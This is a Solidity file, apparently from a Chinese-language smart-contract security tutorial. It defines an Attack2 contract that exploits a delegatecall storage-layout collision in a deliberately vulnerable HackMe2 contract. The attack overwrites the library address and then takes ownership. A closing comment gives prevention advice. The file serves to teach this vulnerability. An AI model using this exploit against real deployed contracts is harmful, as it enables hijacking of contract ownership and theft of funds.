// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "./Vulnerable2.sol";

contract Attack2 {
    // 确保存储布局和 HackMe2 一致
    // 这会允许我们正确的去更新状态变量
    address public lib;
    address public owner;
    uint256 public someNumber;

    HackMe2 public hackMe;

    constructor(HackMe2 _hackMe) {
        hackMe = HackMe2(_hackMe);
        owner = msg.sender;
    }

    function attack() public {
        // 重写 lib的地址
        hackMe.doSomething(uint256(uint160(address(this))));
        // 传入任意数字到参数中，下面的 doSomething() 函数就会被调用
        hackMe.doSomething(1);
    }

    // 函数签名必须匹配 HackeMe.doSomething()
    function doSomething(uint256 _num) public {
        owner = msg.sender;
    }
}
// 预防措施
// 使用无状态库修改变量，避免使用delegatecall，详细可以回顾基础的库知识点
